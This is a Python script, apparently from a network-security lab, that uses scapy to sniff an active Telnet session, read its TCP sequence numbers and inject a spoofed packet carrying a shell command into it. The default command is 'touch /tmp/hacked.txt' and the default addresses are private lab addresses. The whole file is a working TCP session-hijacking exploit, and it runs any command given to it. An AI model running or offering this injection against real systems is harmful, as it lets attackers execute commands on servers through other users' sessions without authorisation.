#!/usr/bin/env python3
import argparse

from scapy.all import IP, Raw, TCP, conf, send, sniff


def parse_args():
    parser = argparse.ArgumentParser(description="Inject a command into an active Telnet session")
    parser.add_argument("--client", default="172.20.0.2")
    parser.add_argument("--server", default="172.20.0.3")
    parser.add_argument("--iface", default="eth0")
    parser.add_argument("--port", type=int, default=23)
    parser.add_argument("--command", default="touch /tmp/hacked.txt")
    parser.add_argument("--timeout", type=float, default=4.0)
    return parser.parse_args()


def main():
    args = parse_args()
    conf.verb = 0
    state = {"client": None, "server": None}
    payload = (args.command + "\r\n").encode()

    def handle(packet):
        if IP not in packet or TCP not in packet:
            return
        ip = packet[IP]
        tcp = packet[TCP]
        segment_len = len(bytes(tcp.payload))

        if ip.src == args.client and ip.dst == args.server and tcp.dport == args.port:
            state["client"] = (int(tcp.sport), int(tcp.seq), segment_len)
        elif ip.src == args.server and ip.dst == args.client and tcp.sport == args.port:
            state["server"] = (int(tcp.dport), int(tcp.seq), segment_len)

    sniff(
        iface=args.iface,
        filter=f"tcp port {args.port}",
        prn=handle,
        store=False,
        timeout=args.timeout,
    )
    if not state["client"] or not state["server"]:
        raise SystemExit("timeout: did not observe both directions")

    client_sport, client_seq, client_len = state["client"]
    _, server_seq, server_len = state["server"]
    client_next = (client_seq + client_len) & 0xFFFFFFFF
    server_next = (server_seq + server_len) & 0xFFFFFFFF

    print(
        f"observed client={args.client}:{client_sport} seq={client_seq} len={client_len} "
        f"server={args.server}:{args.port} seq={server_seq} len={server_len}",
        flush=True,
    )
    print(f"PSH+ACK seq={client_next} ack={server_next} load={payload!r}", flush=True)
    injected = IP(src=args.client, dst=args.server) / TCP(
        sport=client_sport,
        dport=args.port,
        flags="PA",
        seq=client_next,
        ack=server_next,
        window=64240,
    ) / Raw(load=payload)
    send(injected, verbose=False)


if __name__ == "__main__":
    main()
